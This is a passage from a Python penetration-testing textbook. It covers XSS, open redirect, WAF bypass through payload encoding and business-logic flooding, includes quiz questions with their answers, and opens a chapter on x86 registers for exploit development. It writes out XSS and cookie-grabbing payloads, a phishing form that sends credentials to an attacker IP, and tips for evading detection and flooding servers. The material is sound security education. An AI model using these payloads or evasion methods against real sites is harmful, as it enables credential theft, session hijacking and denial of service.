    [https://vulnerable-site.com/info?id=site-is-good](https://vulnerable-site.com/info?id=site-is-good).

    <p>info: site is good.</p>

    The website in this case does not validate the user input; the attacker will abuse that and apply the following attack:

    [https://vulnerable-site.com/info?id=<script>doSomethingEvil();</script](https://vulnerable-site.com/info?id=%3cscript%3edoSomethingEvil();%3c/script)

    <p>inof: <script>doSomethingEvil();</script>

    Once the target user clicks on that link, a malicious code is executed in the user browser using the user session on the application and the malicious code can access any data the user has access to.

*   Stored or persistent XSS: This occurs when the web application gets data from an untrusted source and includes that data in its HTTP responses in a dangerous way. The unsafe data can be submitted to the web application via HTTP requests like comments, chat rooms, customer orders, and blog posts. When a user visits the attacker’s profile page, the malicious code automatically executes in the context of their session. For example:

    The blog profile allows the users to submit messages which other users view:

    <p>Here is my comment!</p>

    The application does not validate user input of the data, so the attacker can easily send a message that attacks other users:

    <p><script>doSomethingEvil();</script> </p>

*   DOM XSS: This occurs when the application holds some client-side JavaScript that processes the data from an untrusted source in a dangerous way, which occurs by writing the data back to the DOM. For example:

    results.innerHTML = Looking for: ' + search;

    var search = document.getElementById('search').value;

    var results = document.getElementById('results');

    The attacker can control the field’s input, and so they can craft a malicious value that makes their script execute like that.

    You searched for: <img src=1 onerror= doSomethingEvil/'>

There is much information we can learn more about cross-site scripting and how to prevent it from here: [https://owasp.org/www-community/attacks/xss/](https://owasp.org/www-community/attacks/xss/)  and [https://owasp.org/www-project-top-ten/2017/A7_2017-Cross-Site_Scripting_(XSS)](https://owasp.org/www-project-top-ten/2017/A7_2017-Cross-Site_Scripting_(XSS)).

Let us jump to the practical part. One of the main things, if you want to detect cross-site scripting, is to use either the manual way, which types the payload in the suspected URL or any POST request. If you receive a POP box, then it is vulnerable or using a scanner to scan the application.

Using scanners is not the best way to detect XSS as most of the scanners nowadays produce many false positive vulnerabilities that occur because scanners use a matching algorithm to look for a pre-defined signature within an HTTP response, and that is not effective in alerting a vulnerability because a text in the HTTP response may alert a critical vulnerability that does not exist.

Also, the scanner can alert vulnerabilities based on reading the HTTP banners which can be wrong. For instance, consider a scenario where a scanner identifies an HTTP banner indicating the presence of Apache 2.2 on an application, and suggests this version is susceptible to XSS vulnerabilities. However, this assessment may not be accurate. There could be another version of Apache installed alongside that the scanner failed to detect, which addresses the previously identified security flaws. Alternatively, the application might be protected by a robust WAF that effectively blocks the execution of XSS payloads. This concept of potential misidentification applies not just to XSS vulnerabilities but to a broad range of security issues. On the other hand, penetration testers try to exploit every vulnerability the scanner produces to verify if the vulnerability exists or not, which is time-consuming, and the results will be based on how are the penetration tester’s skills and if knowledge is good, not on the capabilities of the application vulnerability scanner. Unfortunately, the false positive will continue hoping in the future that will be decreased based on the developers’ skills to change the scanner logic on verifying the vulnerabilities.

Many penetration testers have written many cross-site scripting scanners in Python and other programming languages. So, you can easily find them on the internet but our coming Python script will verify the cross-site scripting vulnerability being produced from the scanners without the need of the browser and the POP-UP Box. Also, our script will have the ability to identify WAF and other features.

What the verification logic will look like? Well, since most of the web application firewalls will block the basic XSS payloads, we will use the first method, which is URL-encoding, to execute the payload. For example, (%22%3Cscript%3Ealert%28%27XSSYF%27%29%3C%2Fscript%3E).

Second, our verification logic looks for the same payload in the HTTP response but when decoded, if it is found, then it will be verified if the target URL is vulnerable to XSS:

![](images/Figure_9.13.png)

Figure 9.13: Cross-site scripting – verification script 1

As we can see in [Figure 9.13](#ch09.xhtml_fig9-13), we have imported the modules (urllib.request), (urllib.error), and (urllib.parse) for handling web requests and errors. We have imported the time module for the various time-related functions and imported re which provides regular expression matching operations. We imported sys which provides access to some variables used or maintained by the interpreter. We imported (gdshortener), which can view stats on shortened URLs and obtain reverse lookup on the URLs. custom is a custom module that we will talk about later. From line 19, we have created a function xss_attack as a dictionary to hold our XSS encoded and decoded payloads:

![](images/Figure_9.14.png)

Figure 9.14: Cross-site scripting – verification script 2

We created a function xxs2 which has 1 input exploit. In line 35, we printed the host which is the suspected vulnerable link plus the payload that exists in the xss_attack dictionary. We used try to run our code and except to handle HTTP errors. From line 38 to line 40, we used the if condition to apply. When the host is not equal to 0, we open the target URL plus the payload and print the source length of the host only, source length of the host, and payload.

From line 42 to line 43, we have used a regular expression to execute and find the encoded payload using lowercase .lower(), if it is found, it will print that our URL is vulnerable which is the first verification.

From line 45 to line 61, we have used the urllib.error module which defines the exception classes for exceptions raised by urllib.request. In this part, the target URL combined with the XSS payload did not return the expected response, it will print that our host is not vulnerable.

We used urllib.error to identify possible WAF on the target host based on the response code. For example, response code 403 may indicate to ModSecurity, response code 999 indicates WebNight firewall and response code 419 may indicate F5 BIG IP being implemented, and so on. Refer to the following figure:

![](images/Figure_9.15.png)

Figure 9.15: Cross-site scripting – verification script 3

As we can see in [Figure 9.15](#ch09.xhtml_fig9-15), we put a nice design of our script. From line 85 to line 87, we took the suspected target URL and read it using the .read() method. From line 89 to line 94, we print the features menu, which is XSS vulnerability confirmation and IP converter, and from line 96 to line 100. we print the target server information along with the feature selection we want to use:

![](images/Figure_9.16.png)

Figure 9.16: Cross-site scripting – verification script 4

As we can see in [Figure 9.16](#ch09.xhtml_fig9-16), we have created a new function ipconvert() which will allow us to convert any IP address to any format of our choice like HEX Lower, HEX Upper, HEX Addr, Dword Addr, and Octal Addr. Why IP converter? Because many web application filters and WAFs have rules to avoid the . DOT in the HTTP request. For example, if we want to use phishing in cross-site scripting to steal the credentials, the attacker will inject a payload with a message (please log in) so we need to send a request which looks like that:

http://localhost:81/DVWA/vulnerabilities/xss_r/?name=<h3>Please login to proceed</h3> <form action=http://192.168.1.45>Username:<br><input type="username" name="username"></br>Password:<br><input type="password" name="password"></br><br><input type="submit" value="Logon"></br>

If there is a filter that has the rule to avoid the . DOT the request, it will be blocked. From line 102 to line 103, we have imported binascii which is a module that contains methods to convert to binary and various other ASCII-encoded binary representations. We imported struct which is a module that is used to convert the native Python data types like strings and numbers into a string of bytes and vice versa and socket module. In line 104, we took the IP as input from the user.

In line 106, we used struct.unpack to convert the IP address (a string) to decimal (Dword). In lines 107 and 108, we used (binascii.hexlify) to convert the IP to HEX lower and upper case. In lines 109 and 110, we converted the IP to Hex and added 0X before every octet by using the split and join method. In line 111, we converted the IP to the OCTAL address, and finally, we printed the results:

![](images/Figure_9.17.png)

Figure 9.17: Cross-site scripting – verification script 5

As we can see in [Figure 9.17](#ch09.xhtml_fig9-17), we created another function XSSConfirm which will apply the second verification of XSS. In line 128 and line 134, we used time.sleep so we can control the time in seconds between every request we sent to avoid detection from the webserver. In line 131, we print the number of XSS payloads we have in xss_attack function. In line 139, we have created a class (custom_check()) that holds all our encoded and decoded XSS payloads that our script will use to verify the XSS vulnerability in the target URL by looking for them in the response.

In [Figure 9.17](#ch09.xhtml_fig9-17) from line 140 to line 150, we are looking for the payload we have executed in the response, if it is found then we print Confirmed Vulnerable. From line 151 to line 155, if the target URL is confirmed vulnerable, we used gdshortener to create and print a shortened URL. Plus, the payload is ready to be sent for a phishing attack:

![](images/Figure_9.18.png)

Figure 9.18: Cross-site scripting – custom.py

As we can see in [Figure 9.18](#ch09.xhtml_fig9-18), we have created another script which is (custom.py), which holds all XSS payloads that the script will use to look for them in the response, which works as a confirmation method after payload execution to make sure the URL Is vulnerable for XSS and not a false positive:

![](images/Figure_9.19.png)

Figure 9.19: Cross-site scripting – verification script 6

In [Figure 9.19](#ch09.xhtml_fig9-19), we continue in case the vulnerability is confirmed and printing the shortened URL+payload. We execute a decoded payload (%3cscript%3ealert(document.cookie)%3c/script%3e) to grab cookies by using the http.cookiejar module. We have also used a custom header to look like the browser is grabbing the cookie. From line 170 to line 176, we print that the target URL is not vulnerable. In case our payload is not found in the response, it means that our second verification has failed:

![](images/Figure_9.20.png)

Figure 9.20: Cross-site scripting – verification script 7

In [Figure 9.20](#ch09.xhtml_fig9-20), we used the if condition to print the choice menu. From line 186 to line 193, we have a choice if we want to save our target URL page code by using urllib.request.urlretrieve. From line 195 to line 205, we have the choice to print the page code in our terminal. So let us start to execute our script:

![](images/Figure_9.21.png)

Figure 9.21: XSS-game.appspot.com

We can test the script using [XSS-game.appspot.com](http://xss-game.appspot.com/) as it is a good start to learn cross-site scripting. As we can see in [Figure 9.21](#ch09.xhtml_fig9-21), we executed the XSS payload and a POP-UP message appeared:

![](images/Figure_9.22.png)

Figure 9.22: XSSYF – part 1 execution

As we can see in [Figure 9.22](#ch09.xhtml_fig9-22), our menu has been printed and we entered the target URL, and it printed the target server information:

![](images/Figure_9.23.png)

Figure 9.23: XSSYF – part 2 execution

As we can see in [Figure 9.23](#ch09.xhtml_fig9-23), we have set the time to 1 second between every request and so it loads 12 payloads, and we can add more payloads. The target URL has been executed along with our payload and it prints the content length before and after adding the payload. The target URL is vulnerable to XSS and once found the payload is in the response, it prints the confirmation (second verification), prints the shortened URL and finally, will print the cookie if they are found:

![](images/Figure_9.24.png)

Figure 9.24: XSSYF – part 3 execution

In [Figure 9.24](#ch09.xhtml_fig9-24) we see that the script gives us the choice if we want to save and print the web page code:

![](images/Figure_9.25.png)

Figure 9.25: XSSYF – part 4 execution

In [Figure 9.25](#ch09.xhtml_fig9-25) we have tested our script against our installed Apache which is behind our ModSecurity and again it prints the webserver information. Also, it executes the XSS payloads but is found that it is not vulnerable as it receives the code 403 in the response and detected that may be ModSecurity is installed on the target server:

![](images/Image221270.png)

Figure 9.26: XSSYF – part 5 execution

As we can see in [Figure 9.26](#ch09.xhtml_fig9-26), in the last part of our script, we have entered the IP address and it has converted the IP in different formats (Hex Lower and Upper case, Hex with (0x), Dword, and Octal).

[Open redirect with Python](#contents.xhtml_sc2_243a)

One of the most common vulnerabilities being discovered by the penetration testers in a web application is an open redirect or invalidated redirects and forwards. This vulnerability is caused when a web application accepts untrusted input from the user that allows the web application to redirect the request to the URL which contained the untrusted input. The attacker modifies the untrusted input to a malicious website that can cause the attacker to launch a phishing scam or steal user credentials.

For example, if we have a vulnerable website like [https://www.vulnerable.com/login.html?Reply=http%3A%2F%2Fvulnerable.com%2Fhomepage](https://www.vulnerable.com/login.html?Reply=http%3A%2F%2Fvulnerable.com%2Fhomepage).

If the Reply parameter shows that the user will be redirected to the website home page after a successful login. If the website does not validate the (Reply) parameter the attacker can manipulate the parameter and send to the user a fake page like that [https://www.vulnerable.com/login.html?Reply=http%3A%2F%2Fmalicious.com%2Fhomepage](https://www.vulnerable.com/login.html?Reply=http%3A%2F%2Fmalicious.com%2Fhomepage). So, our coming script will validate if a target URL is vulnerable to open redirects or not by using the payloads list:

![](images/Figure_9.27.png)

Figure 9.27: Open redirect script

As we can see in [Figure 9.27](#ch09.xhtml_fig9-27), we have imported the requests, os, sys, and colorama modules. In line 6, we take the target URL from the user. In line 7, we have to load the list which contains the open redirects payloads.

In line 9, we have created a function (opener), so the first thing we need to do is read our open redirect payloads. So in line 10, we used the if condition using the os module to check if the file exists or not by using the os.path.isfile method. This will return True if the path is an existing regular file and if not, then the script will exit.

In line 13, we have used the os.access method which will check if we have access to our payload file or not. From line 18 to line 20, we access our payloads list then read the lines inside the txt files.

In line 22, we put the target URL plus the payload into one variable (final). In line 23, we used request.get to read both URL and payload. In line 24, we have used response.history which is a response object that can access certain features such as content, headers, and so on.

In line 25, we used status_code to check the response code, if it is 302 then it will print that the target URL is vulnerable to open redirect since the 302 code represents the redirect, else if the code is not found then it will print not vulnerable. From line 30 to line 37, we have put some exceptions for if the target URL is invalid, or there is any IOError and keyboardinterput. When we execute the code, it shows the following:

![](images/Figure_9.28.png)

Figure 9.28: Open redirect script: Execution

As we can see in [Figure 9.28](#ch09.xhtml_fig9-28), it discovers that the target URL is vulnerable to open redirect based on the payload on our list. It prints an invalid URL since we added a non-exist domain in the list.

[Bypassing web application firewalls](#contents.xhtml_sc2_244a)

WAFs are increasing every day and becoming essential for every organization. As we mentioned before, however, WAFs are the first defender that is needed to bypass penetration testers and attackers. Bypassing web application firewalls is based on the firewall type as every web application firewall has its methods to apply security rules and its profile.

Also, bypassing is based on every vulnerability, which means when we execute a payload for any vulnerability we should understand and analyze the characters being blocked and how to replace them to bypass the web application firewall. Since we have talked about cross-site scripting, let us take some examples.

Imperva Incapsula is one of the famous web applications firewalls that protect against XSS payloads. For example, if we used the basic XSS payload <script>alert(44)</script> or <img/src"y"/onerror="alert(2)"> the request will be blocked. After analysis, we find out that the web application firewall will alert(), confirm(), eval(), and error.alert(). So, we have to look to other alternatives to bypass the filter. One of the methods to bypass the web application firewalls is to use double URL encoding, HTML encoding, and Unicode encoding. F5 web application firewalls can bypass the HTML encoding and double URL encoding only as we can see that every web application firewall has its way to bypass them.

[Encoding your payload](#contents.xhtml_sc2_245a)

We will create a Python script that supports the encoding methods that help us to bypass the different web application firewalls. The logic behind the script is to type the payload and then choose the encoding type:

![](images/Figure_9.29.png)

Figure 9.29: Payload encoder script

As we can see in [Figure 9.29](#ch09.xhtml_fig9-29), we have imported the base64 module that can encrypt strings to base 64\. We imported the re and sys module and the string module which is a utility function, and classes for string manipulation. We imported BINASCII which converts ASCII and binary. From line 9 to line 26, we print the menu and take the payload we want to encode like <script>alert(44)</script> and then choose which encoding we want and if the choice is bigger than 5, the script will exit.

From line 28 to line 35, we created the first encoder which converts the string to base64 using the (base64.standard_ba64encode) method, as shown in the following figure:

![](images/Figure_9.30.png)

Figure 9.30: Payload encoder script – part 2

In lines 38 and 44, we choose our second encoder which converts the payload to HEX using the binascii.b2a.hex method. From line 47 to line 57, our third encoder which is the URL encoding using urllib.parse.qoute and print the result and then it gives us the choice to added double encoding if we want to use urllib.parse.qoute_plus. From line 60 to line 69, we created to encode our payload with HexSemi:

![](images/Figure_9.31.png)

Figure 9.31: Payload encoder script – part 3

In [Figure 9.31](#ch09.xhtml_fig9-31), we created our last encoder which encodes the payload with HTML entities using the replace method and we have two choices that are encoded with single and double quotes and encoding of (<>#) characters. When we execute our script, it will give us the following results:

![](images/Figure_9.32.png)

Figure 9.32: Payload encoder script: Execution

As we can see in [Figure 9.32](#ch09.xhtml_fig9-32), we have encoded our payload using different encoders (base64 – HEX – single and double URL encode – HexSemi - HTML Entities and HTML encode single and double quotes). The encoder can be a part of our previous XSSYF script which you can encode the payload and execute it to a target URL and verify cross-site scripting.

[Business logic vulnerabilities](#contents.xhtml_sc2_246a)

Many web applications suffer from missing security controls like input validation, access control, authentication, authorization, and so on. Business logic vulnerabilities are the way of how an attacker manipulates the legitimate processing flow of an application which leads to negative results for the organization.

Business logic vulnerabilities is a type of vulnerability that we discover after we understand the application processing flow, functionalities, and types of inputs the application accepts. This is why no vulnerability scanner can discover the business logic vulnerabilities, as we should analyze the application manually. That is why the business logic vulnerabilities cause huge damage and are hard to find.

For example, we have a website that sells products and every product has an ID number. Let us say there is a product ID number 45645 and cost 10$. When analyzing the requests, we identify that we can change the ID number to 45677 which is another product that costs 100$, and because there is no input validation, it results in we buy a product cost 100$ with only 10$.

Another example: We can access other user’s information by changing some parameters in the request.

The most common business logic attack vectors are the following:

*   Authentication flags and privilege escalations
*   Exploiting clients side business routines
*   Identity or profile extraction
*   Denial of Services (DoS) caused by business logic
*   Business flow bypass
*   Critical parameter manipulation and access to an unauthorized information
*   Cookie tampering and business process/logic bypass
*   File or unauthorized URL access
*   LDAP parameter identification and critical infrastructure access
*   Business constraint exploitation

One common business logic vulnerability observed in numerous projects is the Denial of Service (DoS) resulting from flawed business logic. This particular issue has been identified across a wide range of web applications, highlighting a prevalent challenge in securing online platforms. Like the functionalities of resetting passwords by sending email reset link, contact us page which allows sending messages to the website support, or register a new account.

All the mentioned functionalities are being set up without captcha implementation. This allows the attacker to create a script to automate the process and flood the web server with thousands of requests or flood the organization’s client’s mailboxes. Let us create a script that can automate the process of flooding caused by the business logic vulnerabilities.

We have installed Mutillidae, it is an open-source web application that allows security enthusiasts and penetration testers to hack a web application. After installation, we viewed the URL [http://192.168.1.99/mutillidae/index.php?page=register.php](http://192.168.1.99/mutillidae/index.php?page=register.php) which allows us to register a new account. So, we have viewed the request through Burp Suite:

![](images/Figure_9.33.png)

Figure 9.33: Business logic vulnerability script

As we can see in [Figure 9.33](#ch09.xhtml_fig9-33), we have entered our data and there is no captcha implemented, so we need to create a script that automates the POST request. We can see on the right side that the response mentioned that the account has been created.

![](images/Figure_9.34.png)

Figure 9.34: Business logic vulnerability script

As we can see in [Figure 9.34](#ch09.xhtml_fig9-34), we have imported the requests module and colorama. We have used while True so it will keep sending the request until we stop it. In line 10, we entered the data as it looks in the Burp Suite request. In line 11, we have used requests.post for the target URL and finally, print the response, as shown:

![](images/Figure_9.35.png)

Figure 9.35: Business logic vulnerability script

As we can see, it gives us the same response that we have seen in Burp Suite, keeping the script running will cause sending thousands of requests to the webserver. In the end, it is important to analyze the request and what the data will look like, and what parameters you need to manipulate before you create the Python script.

[Conclusion](#contents.xhtml_sc2_247a)

In this chapter, we started by learning about the Shodan service and how to use their API to gather information like subdomains of a target website and how to gather information about specific IP addresses. Then we moved to the exploitation part which starts with identifying cross-site trace (XST) using Python. We also learned how to identify every web application firewall (WAF).

We also have learned about the cross-site scripting vulnerability (XSS) and its types. We also learned how to create a Python script to identify and verify cross-site scripting and how to identify a web application firewall using Python. We also learned about the open redirect vulnerability and how to discover them using Python.

We also learned how to bypass the web application firewalls by creating Python scripts that can encode the payloads using different encoding methods. Finally, we have learned how to discover web application business logic vulnerabilities.

In the next chapter, we will start with exploitation development, x86 registers and how Python can be useful during the exploitation development process.

[General questions](#contents.xhtml_sc2_248a)

1.  Shodan is a search engine that penetration testers use in the smart OSINT phase. True/false
2.  Shodan works with an algorithm that can generate a random IPv4 address and collect a real-time list of connected devices online. True/false
3.  Cross-site trace attack is not involved in the use of cross-site scripting. True/false
4.  The web application firewall is a protocol layer 6 in the OSI model. True/false
5.  Web application firewalls are operated by three operation modes (whitelist-based, blacklist based and hybrid model). True/false
6.  Reflected XSS occurs when the web application gets data from an untrusted source and includes that data in its HTTP responses. True/false
7.  Open redirect vulnerability allows the web application to redirect the request to a malicious URL. True/false

[Programming questions](#contents.xhtml_sc2_249a)

1.  We use Shodan.host to query about specific IP. True/false
2.  urllib.parse.qoute is not useful if we want to add the double URL encoding. True/false
3.  response.history is a response object that can access certain features such as content, headers, and so on. True/false
4.  binascii.b2a.hex is not useful if we want to convert stings to HEX. True/false

[Answers](#contents.xhtml_sc3_250a)

General questions:

1.  True
2.  True
3.  False
4.  False
5.  True
6.  False
7.  True

Programming questions:

1.  True
2.  False
3.  True
4.  False

[Programming challenge](#contents.xhtml_sc2_251a)

A penetration tester was assigned to conduct an internal black box assessment for a web application. During the assessment, he/she discovered an ID parameter vulnerable to SQL injection. Create a Python script that can verify SQL injection in a GET request.

[Further readings](#contents.xhtml_sc2_252a)

*   Cross-site scripting: [https://owasp.org/www-community/attacks/xss/](https://owasp.org/www-community/attacks/xss/)
*   Open redirect: [https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html](https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html)
*   urllib.request documentation: [https://docs.python.org/3/library/urllib.request.html](https://docs.python.org/3/library/urllib.request.html)

Join our book’s Discord space

Join the book’s Discord Workspace for Latest updates, Offers, Tech happenings around the world, New Release and Sessions with the Authors:

**[https://discord.bpbonline.com](https://discord.bpbonline.com)**

![](images/fm1.png)

# [CHAPTER 10Exploit Development with Python](#contents.xhtml_ch10a)

[Introduction](#contents.xhtml_sc2_253a)

In this chapter, we will learn and focus on exploitation development, how Python is effective in the exploitation development process, and how it can contribute to Metasploit. To start with exploitation development, we must first understand the central processing unit (CPU) registers and how Windows memory works while the executables run. We need to understand how debuggers work and their structures. In this chapter, we will play with the Intel CPU architecture (x86) registers so they will be easier to understand.

[Structure](#contents.xhtml_sc2_254a)

In this chapter, the following topics will be covered:

*   Intel CPU architecture (x86)
*   General purpose registers
*   Special purpose registers
*   Segment registers
*   EFLAGS register
*   X64 registers
*   Windows memory structure
*   Big and little endian
*   Playing with the stack
*   Debugger tools
*   Immunity Debugger
*   Fuzzing
*   Basic buffer overflow
*   Removing bad characters
*   Building our exploit
*   Exploit development protections

[Objectives](#contents.xhtml_sc2_255a)

By the end of this chapter, you will gain a comprehensive understanding of various foundational concepts in computer architecture and cybersecurity. First, you will learn about Intel’s CPU architecture, specifically the x86, and delve into the roles of its general-purpose and special-purpose registers, along with segment and EFLAGS registers, understanding their unique purposes. Additionally, you will explore the structure of Windows memory and how programs or processes are managed within memory, offering insight into the complex workings of computer systems.

Further, the chapter will guide you through critical system components like the Kernel, Process Environment Block (PEB), Thread Environment Block (TEB), Portable Executable (PE) formats, and dynamic-link libraries (DLLs), demystifying how these elements interact within a computing environment. You will also learn about the stack and heap, two fundamental data structures in programming, and how manipulation of the stack can be leveraged in various computing contexts.

Moreover, you will grasp the concepts of big and little endian data formats, which are essential for understanding data representation and manipulation in exploit development. This knowledge will be crucial as you learn to write exploits, focusing on practicing with tools like the immunity debugger and creating fuzzing scripts to identify vulnerabilities.

The chapter will culminate in teaching you the basics of writing buffer overflow exploits, an essential skill in exploit development. Through hands-on practice, you will understand the mechanics behind exploiting software vulnerabilities and the various protections in place to mitigate such attacks. This comprehensive coverage will not only deepen your understanding of computer systems but also equip you with practical skills in cybersecurity and exploit development.

[Intel CPU architecture (x86)](#contents.xhtml_sc2_256a)

Many users think that they need to master the assembly language to be an exploit writer, which is not true at all. All you need to have is good programming skills and the ability to understand what you see, and some basic assembly language will help. Let us start to understand some concepts.

Exploits are a piece of software or a sequence of commands that abuse the existence of a bug or vulnerability to cause unexpected behavior on computer hardware or software, as they can lead to major damage to systems, networks, and applications. The behaviors result in gaining access and control of a computer or cause a Denial-of-Service (DOS) attack, which makes the software stop responding to any action.

Exploitation development has two types which are local exploit and remote exploit. The remote exploit can gain control of a target system, but the local exploit is a bug in software or process that leads to escalation on higher privilege. Both of them share the same goal, which is to gain unauthorized data access, random code execution, and denial of service.

[General purpose registers](#contents.xhtml_sc2_257a)

CPU registers are small units or storage of memory that reside inside the CPU and are used to access data quickly, but the capacity is limited. CPU registers are important for executing instructions like subtraction, addition, division, and multiplication that are used for logical operations like AND, XOR, OR, and NOT:

![](images/Figure_10.1.png)

Figure 10.1: General purpose register

The general-purpose register is EAX – EBX – ECX – EDX – ESI – EDI – EBP – ESP. The capacity of these registers is 32 bits in its entirety. 1 byte = 1 set of 8 bits. They are described as follows:

*   EAX: The accumulator register is used for common calculations such as ADD, SUB, and the return value of a function. EAX is an efficient register in writing exploits shellcode on a limited buffer space.
*   EBX: EBX or base register has no specific or special purpose but can be used to store data.
*   ECX: ECX or counter register is used as a loop counter and function repetition counter. Also, is used to store any data.
*   EDX: EDX is a data register and used for complex calculations or higher mathematical operations. EDX also stores function variables.

[Special purpose registers](#contents.xhtml_sc2_258a)

The special purpose of registers is the ones that have specific control or data handling task throughout the processing of the program or software like pointing and indexing. They are most popularly used in exploit writing, as they try to manipulate to control the flow of program processes, such as overwriting data or changing controlling instructions. They are described as follows:

*   ESI: ESI or source register is used as a pointer to input an operation. ESI will hold the pointer to the location of a string operation.
*   EDI: EDI or destination register is used for data storage, and its purpose is to store the pointer of functions, like storing the address of a string operation.
*   EBP: EBP, or the base pointer, points to the bottom of the stack. EBP is used to reference variables located on the stack.
*   ESP: ESP or the stack pointer is used to point to the top of the stack, which means the ESP is modified as the program is running, as it changes the pointing point of the stack when new functions are loaded into the stack (increments/decrements).
*   EIP: EIP is also known as the instruction pointer. When we open a program, it has instructions, and EIP points to the memory address of the next instruction to be executed by the CPU. When we are able to overwrite the value of EIP, which is stored on the stack, then we can control the next instruction to be executed. EIP is mostly used for exploit writing.

As mentioned before, the general-purpose registers are 32-bit in their entirety, but we can access them as a whole or as part of the memory, as shown in the following diagram:

![](images/Figure_10.2.png)

Figure 10.2: General purpose register: ACCESS

As we can see in [Figure 10.2](#ch10.xhtml_fig10-2), the registers EAX, EBX, ECX, and EDX have the ability to access the lower part of it which is 16-bit (AX, BX, CX, and DX). We also have the ability to access the lower part of this chunk which is 8-bit (AL, BL, CL, DL) and the higher part of it is 8-bit (AH, BH, CH, DH). The registers (BP, SI, DI, SP) have access only to the 16-bit as a whole.

[Segment registers](#contents.xhtml_sc2_259a)

Segments are a group of 16-bit registers that are defined in a program containing data, code, and stack. Also, segments contain pointers called segment selectors that identify different types of segments in memory. If we want to access any segment in the memory, that segment register must contain the correct segment selector, as shown in the following figure:

![](images/Figure_10.3.png)

Figure 10.3: Segment registers

As we can see in [Figure 10.3](#ch10.xhtml_fig10-3), we have three main segments, and every segment register points to a specific type of storage (code, data, and stack):

*   Code segment: It holds all the instructions to be executed: A 16-bit code segment register or CS that holds the starting address of the code segment.
*   Data segment: It holds data that contains different data types such as data structures or single variables: A 16-bit data segment and all four registers DS, ES, FS, and GS point to the data segment.
*   Stack segment: It contains all data and returns the addresses of the procedures or the subroutines. It is located and implemented in the stack data structure. The SS register points to that stack, where the current thread under execution is stored in the memory.

Note: In the 32-bit protected mode, the program can address a linear address space up to 4GBbytes.

[EFLAGS register](#contents.xhtml_sc2_260a)

The EFLAGS registers are collections of 1-bit flags. They control the CPU’s operation or reflect the outcome of CPU operations. Many instructions involving mathematical and comparison calculations change the status of the flags, and some other conditional instructions test the status flags values to move the control flow to other locations.

Note: A flag is set to 1 when it equals, and a flag is set to 0 when it is reset or cleared.

*   Overflow flag (OF): It indicates when the signed arithmetic operation result is too small or too large to fit into the destination.
*   Direction flag (DF): It is used to determine the direction for moving or comparing string data or string processing. When the DF value is 0, it means auto-increment, which indicates that they process the string from lower to higher address, or the value is set to 1 or auto-decrement, which indicates that the process of the string is from higher to lower address.
*   Interrupt flag (IF): It is used to determine the external interrupts, like keyboard entry, flash, and so on. This means that it ignores the external interrupts when the value is set to 0, and enables them when the value is set to 1.
*   Trap flag (TF): It allows setting the operation of the processor, which enables the single-step mode. It generates a single-step execution for every instruction. This flag is used a lot in reverse engineering when you want to analyze a program.
*   Sign flag (SF): It indicates negative results of a logical arithmetic operation. The SF is set to 1 when results are negative, otherwise, it is set to 0.
*   Zero flag (ZF): It indicates 0 results of arithmetic or comparison operation. When the results are zero the flag is set to 1, otherwise, it is set to 0.
*   Auxiliary carry flag (AF): It contains the carry flag from bit 3 to bit 4, which follows the arithmetic operation. The AF is set to 1-byte, which causes a carry from bit 3 into bit 4.
*   Parity flag (PF): It is used for error checking when the data may be corrupted, and it indicates the total number of 1-bits in the result from the arithmetic operation. An even of 1-bits sets the flag to 0, and an odd number sets the flag to 1.
*   Carry flag (CF): The carry flag is set to 0 or 1 from a high-order after an arithmetic operation.

[X64 registers](#contents.xhtml_sc2_261a)

In the x64 architecture, registers have been extended to 64 bits to handle larger data sizes and address spaces, enhancing performance and capabilities for modern computing needs. Here is a brief explanation of each:

*   RAX (accumulator register): Primarily used for arithmetic, logic operations, and as a return value from functions. It is a general-purpose register with a special role in certain operations.
*   RBX (base register): Often used to hold a base address for data access in memory. It is a general-purpose register that can also be used for arithmetic and logic operations.
*   RCX (counter register): Commonly used as a loop counter due to its role in loop operations. It can also serve general-purpose tasks and is involved in string operations.
*   RDX (data register): Typically used in conjunction with the RAX register for input/output operations and arithmetic operations that produce results larger than 64 bits.
*   RSI (source index): Used in string operations as a pointer to the source data. In data movement operations, RSI serves as a pointer to read data from.
*   RDI (destination index): Similar to RSI but used as a pointer to the destination for data being written or moved. It is central in string and memory operations.
*   RBP (base pointer): Serves as a pointer to the base of the current stack frame, making it essential for navigating the call stack in more complex function calls and recursive operations.
*   RSP (stack pointer): Points to the top of the current stack frame. It’s automatically adjusted on function calls, returns, and when pushing or popping values from the stack.
*   R8 to R15: These additional general-purpose registers expand the register set available in x64, providing more flexibility for holding data and pointers. They can be used similarly to the registers RAX to RDI, significantly enhancing the ability to perform more complex calculations and data handling without frequent memory access.

The expansion to 64-bit registers in the x64 architecture not only allows handling larger data and memory addresses directly but also increases the efficiency of program execution by providing more registers for temporary storage during computations.

[Windows memory structure](#contents.xhtml_sc2_262a)

When we want to write an exploit and abuse program bugs, we first need to understand the Windows memory structures. Windows memory structure has many sections; we need to understand what every section does. The following figure will show the sections and the purpose of each of them:

![](images/Figure_10.4.png)

Figure 10.4: Windows memory structure

It is important to understand every section in the Windows memory structure, but the most section we need to focus on and is used a lot are heap and stack for exploit writing.

[Kernel](#contents.xhtml_sc3_263a)

The kernel section is reserved for device drivers, the Hardware Access Layer (HAL) and other components. The purpose of the kernel mode is to store internal data. Buffering data during the I/O operations or any running program does not have direct access to the kernel. We do not need to have deep knowledge of the kernel section to write exploits, as the kernel has its own attacks.

[Process Environment Block](#contents.xhtml_sc3_264a)

The Process Environment Block (PEB) is a process’s user mode, , and it has existed since the introduction of Win2k (Windows 2000). The PEB is created by the kernel but is operated in the user mode. It is a place that holds components or data of a running process under its field value, such as loaded modules (DLLs), image file path, command line parameters passed with the process, and image name. Some field structures themselves contain even more data.

Every running process has its process environment block. Windows kernel will have access to the PEB of the user-mode process to keep track of some data stored within it, but any information that the system needs is stored in memory that does not have access to kernel components. Much information about malicious executables and DLLs exists in PEB. Refer to the following figure:

![](images/Figure_10.5.png)

Figure 10.5: Windbg - PEB

As we can see in [Figure 10.5](#ch10.xhtml_fig10-5), the Windbg is a multipurpose debugging tool for Windows and we used the !peb extension (PEB) to give us information of running process like basic image information (base address, version numbers, and module list), process heap information, DLL search path, and environment variables. We do not need to go too deep in this section.

Note: When we start a process in Windows/32 environment, there is a virtual address being assigned to it. In Win32, the address range is from 0x00000000 to 0xFFFFFFFF, which is the userland, and from 0x7FFFFFFF to 0xFFFFFFFF is for the kernel processes.

[Thread Environment Block](#contents.xhtml_sc3_265a)

